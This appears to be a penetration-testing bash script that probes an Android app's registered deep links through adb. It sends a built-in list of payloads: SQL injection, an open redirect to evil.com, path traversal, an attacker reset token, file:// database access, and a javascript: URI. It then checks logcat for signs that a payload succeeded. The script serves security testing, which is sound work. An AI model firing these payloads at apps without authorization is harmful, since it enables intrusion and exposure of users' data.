#!/usr/bin/env bash
#
# test-deeplinks.sh — probe an app's registered deep links with a list of
# payloads (M4: insufficient input validation, M5: open redirect, M9).
#
# Requires: adb, an installed target app. Collects the scheme/host from the
# manifest first (provide an APK to auto-extract).
#
# Usage:
#   ./scripts/android/test-deeplinks.sh <package> [target.apk]
#
#   e.g. ./scripts/android/test-deeplinks.sh com.target.app ./target.apk

set -euo pipefail

PKG="${1:?usage: $0 <package> [target.apk]}"
APK="${2:-}"

declare -a PAYLOADS=(
    "https://target.app/user?id=1"
    "https://target.app/user?id=2' OR '1'='1"
    "https://target.app/redirect?url=https://evil.com"
    "https://target.app/file?path=../../../../etc/hosts"
    "targetscheme://reset?token=attacker_token"
    "targetscheme://open?url=file:///data/data/$PKG/databases/app.db"
    "javascript:alert(1)"
)

if [[ -n "$APK" ]]; then
    echo "[*] Extracting deeplink schemes from $APK ..."
    WORK="$(mktemp -d)"
    apktool d -f -s "$APK" -o "$WORK/decoded" >/dev/null 2>&1 || true
    SCHEMES=$(grep -oP '(?<=android:scheme=")[^"]+' "$WORK/decoded/AndroidManifest.xml" | sort -u || true)
    rm -rf "$WORK"
    echo "    Schemes: ${SCHEMES:-<none found>}"
fi

echo "[*] Ensure app is installed and device is ready."
adb get-state >/dev/null

for payload in "${PAYLOADS[@]}"; do
    echo ""
    echo ">>> Trying: $payload"
    adb shell am start -a android.intent.action.VIEW -d "$payload" "$PKG" 2>&1 \
        || adb shell am start -a android.intent.action.VIEW -d "$payload"
    sleep 2
    echo "    (observe app behavior in the app UI / logcat:)"
    adb logcat -d -t 20 | grep -iE "FATAL|Exception|SQLite|javascript|redirect" || true
done

echo ""
echo "[*] Deep link probing complete. Review logcat + UI behavior for:"
echo "    SQLi, path traversal, open redirect, JS bridge exposure, crashes."